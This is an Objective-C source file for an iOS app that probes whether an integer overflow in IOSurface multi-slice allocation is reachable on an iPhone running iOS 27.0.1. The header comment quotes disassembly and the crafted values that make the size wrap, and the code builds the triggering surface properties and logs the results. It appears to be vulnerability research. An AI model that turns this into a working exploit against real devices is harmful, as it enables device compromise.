// F1Probe — test whether IOSurface multi-slice interchange allocation overflows
// (F1OOB) on iPhone 15 Pro Max / iOS 27.0.1.
//
// We only call IOSurfaceCreate() with a crafted IOSurfacePlaneInfo and read back
// IOSurfaceGetAllocSize().  No GPU work here.
//
// Static evidence (27.0.1..27.3): IOSurface __TEXT_EXEC does
//     add w11, w9, w8      ; (HeaderRegionBytesPerSlice + DataRegionBytesPerSlice)
//     ldr w10, [x19, #0x3b8] ; sliceCount
//     mul w12, w11, w10    ; 32-bit multiply -> wraps
//     cmp x11, x12         ; vs planeSize (64-bit)
//     b.lo -> log "greater than total planeSize"
// With data=0x4000, header=0x40000000, sliceCount=4 the product wraps to 0x10000.
// If IOSurfaceCreate accepts the properties and AllocSize comes back ~0x10000
// (instead of ~4 GiB), the overflow is reachable on this device.

#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <CoreFoundation/CoreFoundation.h>
#import <dlfcn.h>
#import <stdio.h>
#import <stdarg.h>
#import <unistd.h>

typedef struct __IOSurface *IOSurfaceRef;
static IOSurfaceRef (*pCreate)(CFDictionaryRef) = NULL;
static size_t (*pAllocSize)(IOSurfaceRef) = NULL;
static void *(*pBase)(IOSurfaceRef) = NULL;
static uint32_t (*pGetID)(IOSurfaceRef) = NULL;
static size_t (*pPlaneCount)(IOSurfaceRef) = NULL;
static FILE *glog = NULL;

static void L(NSString *fmt, ...) {
    if (!glog) return;
    va_list a; va_start(a, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:a];
    va_end(a);
    fprintf(glog, "%s\n", s.UTF8String);
    fflush(glog);
}

static void seti(CFMutableDictionaryRef d, const char *k, long long v) {
    CFStringRef ks = CFStringCreateWithCString(NULL, k, kCFStringEncodingUTF8);
    CFNumberRef n = CFNumberCreate(NULL, kCFNumberLongLongType, &v);
    CFDictionarySetValue(d, ks, n);
    CFRelease(n); CFRelease(ks);
}
static void setd(CFMutableDictionaryRef d, const char *k, CFDictionaryRef v) {
    CFStringRef ks = CFStringCreateWithCString(NULL, k, kCFStringEncodingUTF8);
    CFDictionarySetValue(d, ks, v);
    CFRelease(ks);
}

static void runOne(const char *name, int usePlane, int ptype, long long data,
                   long long hdr, long long slices, long long planeSize,
                   int topType) {
    CFMutableDictionaryRef d = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    seti(d, "IOSurfaceWidth", 64);
    seti(d, "IOSurfaceHeight", 64);
    seti(d, "IOSurfaceBytesPerRow", 256);
    seti(d, "IOSurfaceBytesPerElement", 4);
    seti(d, "IOSurfaceAllocSize", 0x10000);
    seti(d, "IOSurfaceSliceCount", slices);
    if (topType >= 0) seti(d, "IOSurfaceCompressionType", topType);

    if (usePlane) {
        CFMutableDictionaryRef pl = CFDictionaryCreateMutable(NULL, 0,
            &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
        seti(pl, "IOSurfacePlaneWidth", 64);
        seti(pl, "IOSurfacePlaneHeight", 64);
        seti(pl, "IOSurfacePlaneBytesPerRow", 256);
        seti(pl, "IOSurfacePlaneBytesPerElement", 4);
        seti(pl, "IOSurfacePlaneSize", planeSize);
        if (ptype >= 0) seti(pl, "IOSurfacePlaneCompressionType", ptype);
        seti(pl, "IOSurfacePlaneDataRegionBytesPerSlice", data);
        seti(pl, "IOSurfacePlaneHeaderRegionBytesPerSlice", hdr);
        CFArrayRef arr = CFArrayCreate(NULL, (const void **)&pl, 1,
                                       &kCFTypeArrayCallBacks);
        setd(d, "IOSurfacePlaneInfo", arr);
        CFRelease(arr); CFRelease(pl);
    }

    IOSurfaceRef s = pCreate ? pCreate(d) : NULL;
    if (!s) {
        L(@"[%s] create -> NULL", name);
    } else {
        size_t as = pAllocSize ? pAllocSize(s) : 0;
        L(@"[%s] create OK alloc=0x%zx id=0x%x planes=%zu base=%p",
          name, as, pGetID ? pGetID(s) : 0,
          pPlaneCount ? pPlaneCount(s) : 0, pBase ? pBase(s) : NULL);
        CFRelease(s);
    }
    CFRelease(d);
}

static void runAll(void) {
    L(@"=== F1Probe start ===");
    void *h = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_NOW);
    if (!h) h = dlopen("IOSurface", RTLD_NOW);
    if (!h) { L(@"[!] dlopen IOSurface failed: %s", dlerror()); return; }
    pCreate = dlsym(h, "IOSurfaceCreate");
    pAllocSize = dlsym(h, "IOSurfaceGetAllocSize");
    pBase = dlsym(h, "IOSurfaceGetBaseAddress");
    pGetID = dlsym(h, "IOSurfaceGetID");
    pPlaneCount = dlsym(h, "IOSurfaceGetPlaneCount");
    L(@"symbols create=%p alloc=%p base=%p id=%p planes=%p",
      pCreate, pAllocSize, pBase, pGetID, pPlaneCount);
    if (!pCreate || !pAllocSize) { L(@"[!] missing symbols"); return; }

    runOne("plain-ctl", 0, -1, 0, 0, 1, 0, -1);
    runOne("plane-ctl", 1, -1, 0, 0, 1, 0x10000, -1);
    runOne("plane-ct3", 1, 3, 0x4000, 0x40000000LL, 4, 0x10000, -1);
    runOne("plane-ct4", 1, 4, 0x4000, 0x40000000LL, 4, 0x10000, -1);
    runOne("plane-ct5", 1, 5, 0x4000, 0x40000000LL, 4, 0x10000, -1);
    runOne("plane-ct4-top4", 1, 4, 0x4000, 0x40000000LL, 4, 0x10000, 4);
    runOne("plane-ct4-s1", 1, 4, 0x4000, 0x40000000LL, 1, 0x10000, -1);
    runOne("noplane-top4-s4", 0, -1, 0, 0, 4, 0x10000, 4);
    L(@"=== F1Probe done ===");
}

@interface AD : UIResponder <UIApplicationDelegate>
@property (nonatomic, strong) UIWindow *window;
@property (nonatomic, strong) UILabel *label;
@end
@implementation AD
- (BOOL)application:(UIApplication *)app didFinishLaunchingWithOptions:(NSDictionary *)o {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    NSString *dir = docs.firstObject ?: NSTemporaryDirectory();
    glog = fopen([[dir stringByAppendingPathComponent:@"f1probe.log"] UTF8String], "a");
    self.window = [[UIWindow alloc] initWithFrame:UIScreen.mainScreen.bounds];
    UIViewController *root = [UIViewController new];
    root.view.backgroundColor = [UIColor blackColor];
    UILabel *lab = [[UILabel alloc] initWithFrame:CGRectInset(UIScreen.mainScreen.bounds, 16, 60)];
    lab.text = @"f1probe: IOSurface multi-slice overflow";
    lab.textColor = [UIColor greenColor];
    lab.numberOfLines = 0;
    lab.font = [UIFont monospacedSystemFontOfSize:12 weight:UIFontWeightRegular];
    [root.view addSubview:lab];
    self.label = lab;
    self.window.rootViewController = root;
    [self.window makeKeyAndVisible];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool { runAll(); }
        dispatch_async(dispatch_get_main_queue(), ^{
            self.label.text = @"f1probe done - see Files/f1probe.log";
            dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.5 * NSEC_PER_SEC)),
                           dispatch_get_main_queue(), ^{ exit(0); });
        });
    });
    return YES;
}
@end

int main(int argc, char *argv[]) {
    @autoreleasepool { return UIApplicationMain(argc, argv, nil, NSStringFromClass([AD class])); }
}
